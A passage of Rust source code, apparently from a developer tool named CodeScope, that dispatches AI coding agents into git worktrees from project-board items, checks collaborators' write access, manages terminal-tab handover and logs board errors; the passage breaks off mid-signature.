fn tab_at_handover(tab: &TabProbe) -> TabAtHandover {
    if tab.restarting {
        return TabAtHandover::Busy;
    }
    let state = match (tab.running, tab.idle) {
        (Some([]), _) => TabAtHandover::Shell,
        (Some(_), _) if tab.shell_gone => TabAtHandover::Other,
        (Some(_), _) if tab.stopped => TabAtHandover::Stopped,
        (Some(_), Some(true)) if tab.typed => TabAtHandover::Draft,
        (Some(_), Some(true)) => TabAtHandover::Idle,
        (Some(_), Some(false)) => TabAtHandover::Busy,
        _ => TabAtHandover::Other,
    };
    match state {
        TabAtHandover::Shell | TabAtHandover::Other if tab.launched_lately => TabAtHandover::Busy,
        state => state,
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Recorded {
    Fresh,
    Open { index: usize, typed: bool },
    Closed,
}

fn recorded_at(session: Option<(&str, bool)>, tabs: &[(&str, bool)]) -> Recorded {
    let Some((row, closed)) = session else {
        return Recorded::Fresh;
    };
    match tabs.iter().position(|(tab, _)| *tab == row) {
        Some(index) => Recorded::Open {
            index,
            typed: tabs[index].1,
        },
        None if closed => Recorded::Closed,
        None => Recorded::Fresh,
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Handover {
    Type(usize),
    ResumeIn(usize),
    Reopen,
    NewTab,
    Wait(Hold),
}

fn handover_to(tabs: &[TabAtHandover], recorded: Recorded) -> Handover {
    if let Some(index) = tabs.iter().position(|t| *t == TabAtHandover::Idle) {
        Handover::Type(index)
    } else if tabs.contains(&TabAtHandover::Busy) {
        Handover::Wait(Hold::SessionBusy)
    } else if tabs.contains(&TabAtHandover::Stopped) {
        Handover::Wait(Hold::SessionStopped)
    } else if tabs.contains(&TabAtHandover::Draft) {
        Handover::Wait(Hold::UnsentInput)
    } else if tabs.contains(&TabAtHandover::Other) {
        Handover::Wait(Hold::OtherProgram)
    } else {
        match recorded {
            Recorded::Open { typed: true, .. } => Handover::Wait(Hold::UnsentInput),
            Recorded::Open { index, .. } => Handover::ResumeIn(index),
            Recorded::Closed => Handover::Reopen,
            Recorded::Fresh => Handover::NewTab,
        }
    }
}

struct Resume {
    row: String,
    line: String,
    closed: bool,
}

fn resume_of(
    session: Session,
    profile: &AgentProfile,
    has_transcript: impl FnOnce(&AgentProfile, &str, &str) -> bool,
) -> Option<Resume> {
    if session.agent_id.as_deref() != Some(profile.id.as_str()) {
        return None;
    }
    let agent_session = session.agent_session_id?;
    let line = resume_for_task(profile, &agent_session)?;
    if !has_transcript(profile, &session.worktree_path, &agent_session) {
        return None;
    }
    Some(Resume {
        row: session.id,
        line,
        closed: session.closed_at.is_some(),
    })
}

fn has_transcript(profile: &AgentProfile, working_directory: &str, agent_session: &str) -> bool {
    use codescope_core::agents::{claude, codex};
    let launch = codescope_core::build_new_session_auto_type(profile);
    match codescope_core::agent_id_from_auto_type(launch.as_deref()) {
        Some(AgentId::Claude) => claude::telemetry::default_projects_root().is_some_and(|root| {
            claude::telemetry::transcript_path(&root, working_directory, agent_session).is_file()
        }),
        Some(AgentId::Codex) => codex::telemetry::default_codex_home().is_some_and(|home| {
            let sessions = codex::telemetry::sessions_root(&home);
            codex::discovery::locate_rollout(&sessions, agent_session).is_some()
        }),
        _ => false,
    }
}

enum HandoverTarget {
    Session(Reach),
    NewTab,
    Wait(Hold),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum FindingsGate {
    Settled(RemindBy),
    Wait,
    Held(HeldBy),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum HeldBy {
    Program,
    QuietAgent,
    StoppedSession,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RemindBy {
    Typing(usize),
    Notice,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Turn {
    Ended,
    Running,
    Quiet,
    Unknown,
}

fn turn_of(state: codescope_core::SessionState, quiet_timeout: bool) -> Turn {
    use codescope_core::SessionState;
    match state {
        _ if quiet_timeout => Turn::Quiet,
        SessionState::Idle => Turn::Ended,
        SessionState::Busy | SessionState::PendingToolUse => Turn::Running,
        SessionState::Unknown => Turn::Unknown,
    }
}

fn findings_gate(tabs: &[(TabAtHandover, Turn)]) -> FindingsGate {
    let other = |turn: Turn| tabs.contains(&(TabAtHandover::Other, turn));
    if tabs.iter().any(|(state, _)| *state == TabAtHandover::Busy) || other(Turn::Running) {
        return FindingsGate::Wait;
    }
    if other(Turn::Unknown) {
        return FindingsGate::Held(HeldBy::Program);
    }
    if other(Turn::Quiet) {
        return FindingsGate::Held(HeldBy::QuietAgent);
    }
    if tabs.iter().any(|(state, _)| *state == TabAtHandover::Stopped) {
        return FindingsGate::Held(HeldBy::StoppedSession);
    }
    let idle = tabs.iter().position(|(state, _)| *state == TabAtHandover::Idle);
    FindingsGate::Settled(idle.map_or(RemindBy::Notice, RemindBy::Typing))
}

#[derive(Clone)]
struct Place {
    create: bool,
    project_id: String,
    path: PathBuf,
    branch: String,
    pool: Option<PoolPlace>,
    /// Whether its dispatch is parked, so its local branch is checked out as it is.
    parked: bool,
}

/// The pool worktree a start takes (ADR-0038).
#[derive(Clone)]
struct PoolPlace {
    /// Its place in the project's list, from 1.
    index: u32,
    /// The branch of the item that holds it now, whose dispatch is parked once it is taken.
    holder_branch: Option<String>,
}

/// The pool worktree `item_id` takes among `worktrees`, as [`AppShell::pool_worktrees`] lists
/// them, with its place; `None` while each is busy.
fn choose_pool_worktree(
    item_id: &str,
    last: Option<&str>,
    worktrees: &[(PoolWorktree, Option<String>)],
) -> Option<(PathBuf, PoolPlace)> {
    let facts: Vec<PoolWorktree> = worktrees.iter().map(|(facts, _)| facts.clone()).collect();
    let at = match choose(item_id, last, &facts) {
        PoolChoice::Held(at) | PoolChoice::Take(at) => at,
        PoolChoice::Wait => return None,
    };
    let (facts, branch) = &worktrees[at];
    let pool = PoolPlace {
        index: u32::try_from(at + 1).unwrap_or(u32::MAX),
        holder_branch: facts.holder.as_ref().and(branch.clone()),
    };
    Some((PathBuf::from(&facts.path), pool))
}

/// The Claude Code processes that run now, with the ones CodeScope's tabs started.
struct OutsideClaude {
    processes: Vec<live_session::LiveProcess>,
    running: HashSet<u32>,
    ours: HashSet<u32>,
}

impl OutsideClaude {
    fn now(shell: &AppShell, cx: &App) -> Self {
        let sessions = live_session::default_sessions_dir();
        let processes = sessions.map_or_else(Vec::new, |dir| {
            live_session::interactive_processes(&dir)
        });
        if processes.is_empty() {
            return Self {
                processes,
                running: HashSet::new(),
                ours: HashSet::new(),
            };
        }
        let table = process_tree::process_table();
        let ours = shell
            .groups
            .iter()
            .flat_map(|group| group.tabs.iter())
            .filter_map(|tab| tab.terminal.read(cx).child_pid())
            .flat_map(|pid| {
                let mut tree = process_tree::descendants(pid, &table);
                tree.push(pid);
                tree
            })
            .collect();
        Self {
            processes,
            running: table.iter().map(|(pid, _)| *pid).collect(),
            ours,
        }
    }

    /// How many of them run in the worktree at `path` from outside CodeScope.
    fn in_worktree(&self, path: &str) -> usize {
        live_session::started_elsewhere(&self.processes, path, &self.running, &self.ours)
    }
}

struct SessionOf {
    agent: Option<String>,
    working: Option<bool>,
}

fn runs_another_agent(tab: Option<&str>, wanted: Option<&str>) -> bool {
    matches!((tab, wanted), (Some(tab), Some(wanted)) if tab != wanted)
}

fn tab_free(state: TabAtHandover, turn: Turn, typed: bool) -> bool {
    !typed
        && match state {
            TabAtHandover::Shell | TabAtHandover::Idle => true,
            TabAtHandover::Other => turn == Turn::Ended,
            TabAtHandover::Draft | TabAtHandover::Busy | TabAtHandover::Stopped => false,
        }
}

fn passed_over(
    tab: Option<&str>,
    round: Option<&str>,
    (state, turn, typed): (TabAtHandover, Turn, bool),
) -> bool {
    runs_another_agent(tab, round) && tab_free(state, turn, typed)
}

fn takes_a_task(profile: &AgentProfile) -> bool {
    codescope_core::build_new_session_auto_type(profile)
        .is_some_and(|launch| launch_with_task(&launch, "").is_some())
}

fn fresh_access(
    access: &HashMap<(String, String), (bool, Instant)>,
) -> HashMap<(String, String), bool> {
    access
        .iter()
        .filter(|(_, (_, at))| at.elapsed() < ACCESS_RECHECK_AFTER)
        .map(|(key, (can_write, _))| (key.clone(), *can_write))
        .collect()
}

fn usable_access(answer: Option<&(bool, Instant)>, now: Instant) -> Option<bool> {
    answer
        .filter(|(_, at)| now.saturating_duration_since(*at) < ACCESS_EXPIRES_AFTER)
        .map(|(can_write, _)| *can_write)
}

fn access_key(repository: &str, login: &str) -> (String, String) {
    (repository.to_ascii_lowercase(), login.to_ascii_lowercase())
}

/// Read every board, and for items in trigger columns their last moves, who is signed in to
/// each host, the write access of teammates who moved them, and the projects' remotes while an
/// item is in a trigger column or a worktree holds a dispatch.
pub(crate) fn read_boards(input: ReadInput) -> ReadOutput {
    let mut output = ReadOutput::default();
    let mut viewers = input.viewers;
    let mut viewer_of = |host: &Host, output: &mut ReadOutput| -> Option<Viewer> {
        if let Some(viewer) = viewers.get(host) {
            return Some(viewer.clone());
        }
        if output.viewers.iter().any(|(read, _)| read == host) {
            return None;
        }
        let fetched = host.api().viewer().map_err(|err| format!("{err:#}"));
        if let Ok(viewer) = &fetched {
            viewers.insert(host.clone(), viewer.clone());
        }
        output.viewers.push((host.clone(), fetched.clone()));
        fetched.ok()
    };
    let mut any_trigger = false;
    for (url, stored, host) in input.boards {
        let Some(host) = host else {
            output.boards.push(BoardFetch {
                url,
                board: Err("this is no board URL CodeScope can read".to_string()),
                triggers: None,
                turns: None,
                workflows: None,
            });
            continue;
        };
        let api = host.api();
        let viewer = viewer_of(&host, &mut output);
        let board = api.read_board(&url).map_err(|err| format!("{err:#}"));
        let triggers = board.as_ref().ok().and_then(|board| {
            let ids = trigger_content_ids(board, &effective_mapping(board, &stored));
            if ids.is_empty() {
                return Some(TriggerReads::default());
            }
            any_trigger = true;
            api.trigger_reads(board, &ids)
                .inspect_err(|err| eprintln!("warning: couldn't read moves on {url}: {err:#}"))
                .ok()
        });
        if let (Ok(board), Some(found), Some(viewer)) = (&board, &triggers, &viewer) {
            let known = &input.known_access;
            check_access(api.as_ref(), board, &found.changes, viewer, known, &mut output.access);
        }
        let turns = board.as_ref().ok().and_then(|board| {
            let mapping = effective_mapping(board, &stored);
            let ids: Vec<String> = board
                .items
                .iter()
                .filter(|item| reads_pull_request(item, board.role_of(item, &mapping)))
                .filter_map(|item| item.content_id.clone())
                .collect();
            if ids.is_empty() {
                return Some(HashMap::new());
            }
            api.turn_reads(&ids)
                .inspect_err(|err| eprintln!("warning: couldn't read turns on {url}: {err:#}"))
                .ok()
        });
        let workflows = (board.is_ok() && input.workflows_due.contains(&url)).then(|| {
            api.enabled_workflows(&url).map_err(|err| {
                eprintln!("warning: couldn't read workflows on {url}: {err:#}");
                format!("{err:#}")
            })
        });
        output.boards.push(BoardFetch {
            url,
            board,
            triggers,
            turns,
            workflows,
        });
    }
    if !input.discussions.is_empty() {
        let hosts: Vec<Host> = input.discussions.iter().map(|d| d.host.clone()).collect();
        for host in hosts {
            viewer_of(&host, &mut output);
        }
        output.discussions =
            read_discussions(&input.discussions, &input.known_access, &mut output.access);
    }
    if (any_trigger || input.dispatched) && let Some(projects) = input.projects {
        output.remotes = Some(read_remotes(projects));
    }
    output
}

/// The remotes of each `(project id, path)`; a project whose remotes can't be read has none.
pub(crate) fn read_remotes(projects: Vec<(String, String)>) -> Vec<ProjectRemotes> {
    projects
        .into_iter()
        .map(|(project_id, path)| ProjectRemotes {
            remotes: codescope_core::git::remote_urls(Path::new(&path)).unwrap_or_default(),
            project_id,
            path,
        })
        .collect()
}

fn check_access(
    api: &dyn BoardHost,
    board: &Board,
    changes: &HashMap<String, StatusChange>,
    viewer: &Viewer,
    known: &HashMap<(String, String), bool>,
    found: &mut Vec<((String, String), Option<bool>)>,
) {
    for item in &board.items {
        let (Some(id), Some(repository)) = (&item.content_id, &item.repository) else {
            continue;
        };
        let Some(login) = changes
            .get(id)
            .and_then(|change| mover_to_check(item, change, &viewer.login))
        else {
            continue;
        };
        check_write_access(api, repository, login, known, found);
    }
}

fn check_write_access(
    api: &dyn BoardHost,
    repository: &str,
    login: &str,
    known: &HashMap<(String, String), bool>,
    found: &mut Vec<((String, String), Option<bool>)>,
) {
    let key = access_key(repository, login);
    if known.contains_key(&key) || found.iter().any(|(k, _)| *k == key) {
        return;
    }
    let answer = api
        .can_write(repository, login)
        .inspect_err(|err| {
            eprintln!("warning: couldn't check {login}'s access to {repository}: {err:#}")
        })
        .ok();
    found.push((key, answer));
}

fn read_discussions(
    reads: &[DiscussionRead],
    known: &HashMap<(String, String), bool>,
    found: &mut Vec<((String, String), Option<bool>)>,
) -> Option<HashMap<String, Discussion>> {
    let mut hosts: Vec<&Host> = Vec::new();
    for read in reads {
        if !hosts.contains(&&read.host) {
            hosts.push(&read.host);
        }
    }
    let mut discussions = HashMap::new();
    for host in hosts {
        let api = host.api();
        let here: Vec<&DiscussionRead> = reads.iter().filter(|r| r.host == *host).collect();
        let ids: Vec<String> = here.iter().map(|r| r.content_id.clone()).collect();
        let comments = api
            .comments(&ids)
            .inspect_err(|err| eprintln!("warning: couldn't read the answers: {err:#}"))
            .ok()?;
        for read in here {
            let Some(list) = comments.get(&read.content_id) else {
                continue;
            };
            let found_here = discussion(
                api.as_ref(),
                list,
                &read.repository,
                &read.findings_url,
                &read.since,
                known,
                found,
            );
            discussions.insert(read.content_id.clone(), found_here);
        }
    }
    Some(discussions)
}

/// The decision points of the findings comment among `comments`, and the answers after it.
/// Write access that `known` doesn't cover is checked and added to `found`.
fn discussion(
    api: &dyn BoardHost,
    comments: &[Comment],
    repository: &str,
    findings_url: &str,
    since: &str,
    known: &HashMap<(String, String), bool>,
    found: &mut Vec<((String, String), Option<bool>)>,
) -> Discussion {
    let points = comments
        .iter()
        .find(|c| c.url == findings_url)
        .and_then(|c| posted_findings(&c.body))
        .map(|findings| findings.decision_points)
        .unwrap_or_default();
    for comment in after_findings(comments, findings_url, since) {
        if let Some(login) = comment.author.as_deref() {
            check_write_access(api, repository, login, known, found);
        }
    }
    let can_write = |login: &str| known_access(repository, login, known, found).unwrap_or(false);
    let answers = find_answers(comments, findings_url, since, &points, can_write);
    Discussion { points, answers }
}

fn known_access(
    repository: &str,
    login: &str,
    known: &HashMap<(String, String), bool>,
    found: &[((String, String), Option<bool>)],
) -> Option<bool> {
    let key = access_key(repository, login);
    known
        .get(&key)
        .copied()
        .or_else(|| found.iter().find(|(k, _)| *k == key).and_then(|(_, can)| *can))
}

/// The `## Answers` section of the task file of the round after research, read fresh from the
/// item's comments.
fn answers_for_task(job: &Job, from: &AnswersFrom) -> String {
    let record = &job.record;
    let api = job.host.api();
    let comments = api
        .comments(std::slice::from_ref(&record.content_id))
        .inspect_err(|err| {
            eprintln!("warning: couldn't read #{}'s answers: {err:#}", record.number)
        })
        .ok()
        .and_then(|mut found| found.remove(&record.content_id));
    let mut checked = Vec::new();
    let discussion = comments.map(|comments| {
        discussion(
            api.as_ref(),
            &comments,
            &record.repository,
            &from.findings_url,
            &from.since,
            &job.known_access,
            &mut checked,
        )
    });
    let answers = discussion.as_ref().map(|d| d.answers.as_slice());
    answers_section(answers, &from.findings_url, record.kind)
}

/// The host's address, for the lines in `board.log` that are no one board's.
fn host_site(host: &Host) -> String {
    match host {
        Host::GitHub => "https://github.com".to_string(),
        Host::Gitea(account) => account.url.clone(),
    }
}

/// What `board.log` says of a change in reading who is signed in, and the message.
fn viewer_line(change: ReadChange<'_>) -> (&'static str, String) {
    match change {
        ReadChange::Failing(message) => {
            ("Nothing starts: couldn't ask who is signed in", message.to_string())
        }
        ReadChange::ReadsAgain => ("Knows who is signed in again", String::new()),
    }
}

fn create_worktree(job: &Job) -> anyhow::Result<()> {
    let (repo, path, branch, remote) = (&job.repo, &job.path, &job.branch, &job.remote);
    if job.create {
        let take_leave = job.settings.take_leave();
        leave_and_check_out(repo, path, branch, remote, &job.record, job.folder, &take_leave)?;
    }
    if let Some(fork) = &job.record.fork {
        set_fork_push(repo, branch, job.record.number, fork)?;
    }
    exclude_handover_files(path)
}

/// Run the leave of the item that took the worktree at `path` last, unless that is `record`'s
/// own, then check out `branch` there.
fn leave_and_check_out(
    repo: &Path,
    path: &Path,
    branch: &str,
    remote: &str,
    record: &WorktreeDispatch,
    folder: Folder,
    take_leave: &TakeLeave,
) -> anyhow::Result<()> {
    let item = worktree_item(record, branch);
    run_leave(repo, path, remote, take_leave, Some(&item))?;
    check_out(repo, path, branch, remote, record, folder)
}

/// Run the setup in the worktree at `path`, for a pool worktree when `pooled`.
fn set_up(
    repo: &Path,
    path: &Path,
    remote: &str,
    settings: &DispatchSettings,
    pooled: bool,
) -> anyhow::Result<()> {
    let command = settings.setup_command.as_deref();
    let limit = settings.setup_limit();
    match settings.pool.as_ref().filter(|_| pooled) {
        Some(pool) => run_pool_setup(repo, path, remote, command, &pool.setup_inputs, limit),
        None => run_setup(repo, path, remote, command, limit),
    }
}

/// Run the take of `record`'s item, on `branch`, in the worktree at `path`.
fn take(
    repo: &Path,
    path: &Path,
    remote: &str,
    settings: &DispatchSettings,
    (record, branch): (&WorktreeDispatch, &str),
) -> anyhow::Result<()> {
    let item = worktree_item(record, branch);
    run_take(repo, path, remote, &settings.take_leave(), &item, record.round)
}

fn worktree_item(record: &WorktreeDispatch, branch: &str) -> WorktreeItem {
    WorktreeItem {
        number: record.number,
        url: record.url.clone(),
        branch: branch.to_string(),
    }
}

fn check_out(
    repo: &Path,
    path: &Path,
    branch: &str,
    remote: &str,
    record: &WorktreeDispatch,
    folder: Folder,
) -> anyhow::Result<()> {
    match record.kind {
        ItemKind::PullRequest if record.fork.is_some() => {
            add_fork_worktree(repo, path, branch, remote, record.number, folder)
        }
        ItemKind::PullRequest => add_pull_request_worktree(repo, path, branch, remote, folder),
        ItemKind::Issue | ItemKind::Draft => {
            add_dispatch_worktree(repo, path, branch, remote, folder)
        }
    }
}

/// Take a worktree for a parked dispatch, as a round's start does: the pool worktree
/// `back.pool`, or else a new one of its own.
fn take_back(back: &TakeBack) -> anyhow::Result<()> {
    let (repo, path, branch, remote) = (&back.repo, &back.path, &back.branch, &back.remote);
    let (record, settings) = (&back.record, &back.settings);
    let folder = if back.pool.is_some() { Folder::Pool } else { Folder::Parked };
    leave_and_check_out(repo, path, branch, remote, record, folder, &settings.take_leave())?;
    if let Some(fork) = &record.fork {
        set_fork_push(repo, branch, record.number, fork)?;
    }
    exclude_handover_files(path)?;
    set_up(repo, path, remote, settings, back.pool.is_some())?;
    take(repo, path, remote, settings, (record, branch))
}

/// A parked dispatch taking a worktree back for a repair or a reply.
struct TakeBack {
    project_id: String,
    repo: PathBuf,
    path: PathBuf,
    branch: String,
    remote: String,
    pool: Option<PoolPlace>,
    settings: DispatchSettings,
    record: WorktreeDispatch,
}

fn set_up_worktree(job: &mut Job) -> anyhow::Result<()> {
    if job.create {
        set_up(&job.repo, &job.path, &job.remote, &job.settings, job.pool.is_some())?;
    }
    let (repo, path, remote) = (&job.repo, &job.path, &job.remote);
    take(repo, path, remote, &job.settings, (&job.record, &job.branch))?;
    let number = job.record.number;
    let from_fork = job.record.fork.is_some();
    match job.record.round {
        Round::Research => clear_findings(&job.path)?,
        Round::Review => {
            clear_reply(&job.path)?;
            match job.record.kind {
                ItemKind::PullRequest => {
                    let head = if from_fork {
                        fetch_pull_head(&job.repo, &job.remote, number)?
                    } else {
                        fetch_branch_head(&job.repo, &job.remote, &job.branch)?
                    };
                    if let Some(review) = job.record.review.as_mut() {
                        review.start_head = Some(head);
                    }
                }
                ItemKind::Issue | ItemKind::Draft => refresh_start_head(job),
            }
        }
        Round::Implementation => {
            if let Err(err) = link_branch(job) {
                job.link_error = Some(format!("{err:#}"));
            }
        }
    }
    let name = job.settings.skill(job.record.round);
    let path = skill_in(&job.path, name);
    let skill = path.as_deref().map(|path| FoundSkill { name, path });
    let answers = job.answers_from.as_ref().map(|from| answers_for_task(job, from));
    let task = task_file(&job.host.cli(), &job.record, skill, answers.as_deref());
    write_task_file(&job.path, &task)
}

fn link_branch(job: &mut Job) -> anyhow::Result<()> {
    let (repo, remote, branch) = (&job.repo, &job.remote, &job.branch);
    let api = job.host.api();
    if job.record.kind != ItemKind::Issue || !api.links_branches() {
        return Ok(());
    }
    let unlinked = "couldn't link its branch to the issue";
    if let Some(tip) = remote_branch_tip(repo, remote, branch).context(unlinked)? {
        let linked_here = job.record.linked_at.is_none()
            && tracks_same_name(repo, remote, branch)
            && tip == branch_base(repo, &job.path, remote).context(unlinked)?;
        if linked_here {
            job.record.linked_at = Some(tip);
        }
        return Ok(());
    }
    let repository = &job.record.repository;
    let can_write = match job.known_access.get(&access_key(repository, &job.viewer_login)) {
        Some(known) => *known,
        None => api.can_write(repository, &job.viewer_login).context(unlinked)?,
    };
    if !can_write {
        return Ok(());
    }
    let base = branch_base(repo, &job.path, remote).context(unlinked)?;
    api.create_linked_branch(&job.record.content_id, &base, branch).context(unlinked)?;
    job.record.linked_at = Some(base);
    track_remote_branch(repo, remote, branch)
        .context("linked its branch to the issue, but the local branch doesn't track it")
}

async fn on_own_thread<T: Send + 'static>(work: impl FnOnce() -> T + Send + 'static) -> Option<T> {
    let (done, result) = oneshot::channel();
    std::thread::Builder::new()
        .name("dispatch-setup".into())
        .spawn(move || {
            let _ = done.send(work());
        })
        .ok()?;
    result.await.ok()
}

fn skill_in(worktree: &Path, name: &str) -> Option<String> {
    let home = codescope_core::paths::home_dir();
    let skill = find_skill(worktree, home.as_deref(), name)?;
    let shown = match skill.strip_prefix(worktree) {
        Ok(relative) => relative.to_string_lossy().replace('\\', "/"),
        Err(_) => skill.to_string_lossy().into_owned(),
    };
    Some(shown)
}

fn refresh_start_head(job: &mut Job) {
    let Some(number) = job.record.pull_request.as_ref().map(|pr| pr.number) else {
        return;
    };
    let head = match job.host.api().pull_requests(&job.record.repository, &job.branch) {
        Ok(found) => found.into_iter().find(|pr| pr.number == number).map(|pr| pr.head_oid),
        Err(err) => {
            eprintln!("warning: couldn't read the head of PR #{number}: {err:#}");
            None
        }
    };
    if let (Some(head), Some(review)) = (head, job.record.review.as_mut()) {
        review.start_head = Some(head);
    }
}

fn column_now(job: &Job) -> Result<Option<String>, String> {
    job.host
        .api()
        .item_column(&job.record.item_id)
        .map_err(|err| format!("couldn't read its column on the board: {err:#}"))
}

fn left_trigger_column(job: &Job, column_now: Option<&str>) -> Option<MovedInSetup> {
    let record = &job.record;
    let (round, trigger_at) = (record.round, &record.trigger_at);
    MovedInSetup::check(&job.board, round, trigger_at, &job.trigger_column_id, column_now)
}

fn claim_on_board(job: &Job, viewer: &Viewer) -> Vec<String> {
    let mut errors = Vec::new();
    let api = job.host.api();
    if let Some(content_id) = &job.assign_to
        && let Err(err) = api.assign(content_id, viewer)
    {
        errors.push(format!("couldn't assign it to you: {err:#}"));
    }
    if let Err(err) = api.move_item(&job.board, &job.record.item_id, &job.progress_column_id) {
        errors.push(format!("couldn't move it: {err:#}"));
    }
    if let Some(err) = &job.link_error {
        errors.push(err.clone());
    }
    errors
}

impl AppShell {
    /// The read the board poll is about to make.
    pub(crate) fn board_read_input(&mut self, cx: &App) -> ReadInput {
        let state = &self.board.dispatch;
        let local = self.local_projects(cx);
        let read_projects: Vec<(&str, &str)> = state
            .remotes
            .iter()
            .map(|r| (r.project_id.as_str(), r.path.as_str()))
            .collect();
        let same_projects = read_projects.len() == local.len()
            && local.iter().all(|(id, path)| read_projects.contains(&(id.as_str(), path.as_str())));
        let remotes_due = !same_projects
            || state.remotes_read_at.is_none_or(|at| at.elapsed() >= REMOTES_MAX_AGE);
        let records = self.dispatch_records(cx);
        let dispatched = !records.is_empty();
        let discussions = records
            .into_iter()
            .filter_map(|(_, _, _, record)| {
                let posted = record.findings.clone()?;
                let waiting = record.round == Round::Research
                    && posted.outcome == Outcome::DecisionPoints;
                let host = self.host_for(&record.board_url)?;
                waiting.then_some(DiscussionRead {
                    host,
                    content_id: record.content_id,
                    repository: record.repository,
                    findings_url: posted.comment_url,
                    since: record.trigger_at,
                })
            })
            .collect();
        ReadInput {
            boards: self
                .settings
                .boards
                .iter()
                .map(|b| (b.url.clone(), b.columns.clone(), Host::of(b)))
                .collect(),
            viewers: state
                .viewers
                .iter()
                .filter(|(_, (_, at))| at.elapsed() < VIEWER_MAX_AGE)
                .map(|(host, (viewer, _))| (host.clone(), viewer.clone()))
                .collect(),
            known_access: fresh_access(&state.access),
            projects: remotes_due.then_some(local),
            dispatched,
            discussions,
            workflows_due: self
                .settings
                .boards
                .iter()
                .filter(|b| {
                    let read = self.board.reads_by_url.get(&b.url);
                    let warned = read
                        .and_then(|read| read.workflows.as_deref())
                        .is_some_and(moves_back_from_review);
                    let read_at = read.and_then(|read| read.workflows_read_at);
                    warned || read_at.is_none_or(|at| at.elapsed() >= WORKFLOWS_MAX_AGE)
                })
                .map(|b| b.url.clone())
                .collect(),
        }
    }

    /// The projects as the sidebar has them, which follows its own edits as well as this shell's.
    pub(crate) fn current_projects<'a>(&self, cx: &'a App) -> &'a ProjectsConfig {
        self.sidebar.read(cx).projects()
    }

    /// Add the folder at `path` as a project, at the bottom of the sidebar.
    pub(crate) fn add_local_project(&mut self, path: String, cx: &mut Context<Self>) {
        self.sidebar.update(cx, |sidebar, cx| sidebar.add_project(path, None, cx));
    }

    pub(crate) fn local_projects(&self, cx: &App) -> Vec<(String, String)> {
        self.current_projects(cx)
            .projects
            .iter()
            .filter(|p| p.kind == ProjectKind::Local && !p.path.is_empty())
            .map(|p| (p.id.clone(), p.path.clone()))
            .collect()
    }

    /// Take in what a board read found besides the boards themselves.
    pub(crate) fn accept_dispatch_read(&mut self, output: &mut ReadOutput) {
        let state = &mut self.board.dispatch;
        let mut changes = Vec::new();
        for (host, read) in std::mem::take(&mut output.viewers) {
            let now = read.as_ref().map(|_| ()).map_err(String::as_str);
            if let Some(change) = read_change(state.viewer_errors.contains_key(&host), now) {
                changes.push((host_site(&host), viewer_line(change)));
            }
            match read {
                Ok(viewer) => {
                    let switched = state.viewers.get(&host).is_some_and(|(before, _)| {
                        !before.login.eq_ignore_ascii_case(&viewer.login)
                    });
                    if switched {
                        state.access.clear();
                        state.holds.clear();
                        state.startable.clear();
                        state.started.clear();
                        state.failed.clear();
                    }
                    state.viewers.insert(host.clone(), (viewer, Instant::now()));
                    state.viewer_errors.remove(&host);
                }
                Err(err) => {
                    state.viewer_errors.insert(host, err);
                }
            }
        }
        state.keep_access(std::mem::take(&mut output.access));
        if let Some(discussions) = output.discussions.take() {
            state.discussions.extend(discussions);
        }
        if let Some(remotes) = output.remotes.take() {
            state.remotes = remotes;
            state.remotes_read_at = Some(Instant::now());
        }
        for (site, (what, message)) in changes {
            self.log_board_error(BoardError {
                board: &site,
                number: None,
                what,
                message: &message,
                log: None,
            });
        }
    }

    pub(crate) fn dispatch_error(&self) -> Option<&str> {
        self.board.dispatch.viewer_errors.values().next().map(String::as_str)
    }

    /// Append `error` to `board.log`; a write that fails is only printed.
    pub(crate) fn log_board_error(&self, error: BoardError<'_>) {
        let path = self.paths.board_log_file();
        if let Err(err) = error_log::write(&path, &error) {
            eprintln!("warning: couldn't write {}: {err}", path.display());
        }
    }

    /// Append what failed for item `number` on `board_url`, and the whole message, to `board.log`.
    pub(crate) fn log_item_error(
        &self,
        (board_url, number): (&str, u32),
        what: &str,
        message: &str,
    ) {
        let number = Some(number);
        self.log_board_error(BoardError { board: board_url, number, what, message, log: None });
    }

    /// Append what failed for `item_id`, and the whole message, to `board.log`, under the board
    /// and number of its dispatch or else of the board that shows it.
    fn log_dispatch_error(&self, item_id: &str, what: &str, message: &str, cx: &App) {
        let dispatched = self.dispatch_record(item_id, cx).map(|(.., r)| (r.board_url, r.number));
        let shown = || {
            self.board.reads_by_url.iter().find_map(|(url, read)| {
                let item = read.last_good.as_ref()?.items.iter().find(|i| i.id == item_id)?;
                Some((url.clone(), item.number?))
            })
        };
        match dispatched.or_else(shown) {
            Some((board_url, number)) => self.log_item_error((&board_url, number), what, message),
            None => {
                let board = item_id;
                self.log_board_error(BoardError { board, number: None, what, message, log: None });
            }
        }
    }

    /// The host of the board at `board_url`; `None` when it is no board CodeScope knows.
    pub(crate) fn host_for(&self, board_url: &str) -> Option<Host> {
        Host::of_board(board_url, &self.settings.boards)
    }

    /// The host of the board at `board_url`, to call off the UI thread.
    pub(crate) fn board_api(&self, board_url: &str) -> Result<Box<dyn BoardHost>, String> {
        self.host_for(board_url)
            .map(|host| host.api())
            .ok_or_else(|| format!("{board_url} is no board CodeScope knows"))
    }

    /// Who is signed in to the host of the board at `board_url`.
    pub(crate) fn viewer_on(&self, board_url: &str) -> Option<&Viewer> {
        let host = self.host_for(board_url)?;
        self.board.dispatch.viewers.get(&host).map(|(viewer, _)| viewer)
    }

    /// Every dispatch with its project, the worktree it holds and its branch: `None` for one whose
    /// worktree went to another item or is gone (ADR-0038).
    fn dispatch_records(
        &self,
        cx: &App,
    ) -> Vec<(String, Option<PathBuf>, Option<String>, WorktreeDispatch)> {
        self.current_projects(cx)
            .projects
            .iter()
            .flat_map(|p| {
                let held = p.worktrees.iter().filter_map(|wt| {
                    let dispatch = wt.dispatch.clone()?;
                    let path = Some(PathBuf::from(&wt.path));
                    Some((p.id.clone(), path, wt.branch.clone(), dispatch))
                });
                let parked = p.parked.iter().map(|parked| {
                    let branch = Some(parked.branch.clone());
                    (p.id.clone(), None, branch, parked.dispatch.clone())
                });
                held.chain(parked).collect::<Vec<_>>()
            })
            .collect()
    }

    /// Where the next round of `item` works: the worktree its dispatch holds; else, for a project
    /// that names its worktrees (ADR-0038), a free one that `claimed` doesn't hold, or the hold
    /// while none is free; else a new worktree named for its branch.
    fn place_of(
        &self,
        board_url: &str,
        item: &BoardItem,
